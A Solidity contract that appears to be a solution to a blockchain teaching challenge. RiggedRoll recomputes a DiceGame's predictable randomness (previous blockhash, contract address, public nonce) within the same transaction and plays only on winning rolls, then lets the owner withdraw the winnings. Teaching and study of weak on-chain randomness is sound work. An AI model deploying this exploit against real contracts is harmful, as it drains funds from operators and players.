pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    uint256 public constant ROLL_COST = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Predict the DiceGame roll for this block and only play when it is a winning roll (0-5).
    /// @dev DiceGame's "randomness" uses blockhash(block.number - 1), its own address and a public nonce.
    ///      All three are known inside the same transaction, so we can compute the exact same roll.
    function riggedRoll() public {
        uint256 available = address(this).balance;
        if (available < ROLL_COST) revert NotEnoughETH(ROLL_COST, available);

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   RiggedRoll predicted roll:", roll);

        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    /// @notice Withdraw winnings to any address (owner only)
    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool sent, ) = payable(_addr).call{ value: _amount }("");
        if (!sent) revert WithdrawFailed(_addr, _amount);
    }

    /// @notice Accept ETH (funding + prize payouts from DiceGame)
    receive() external payable {}
}
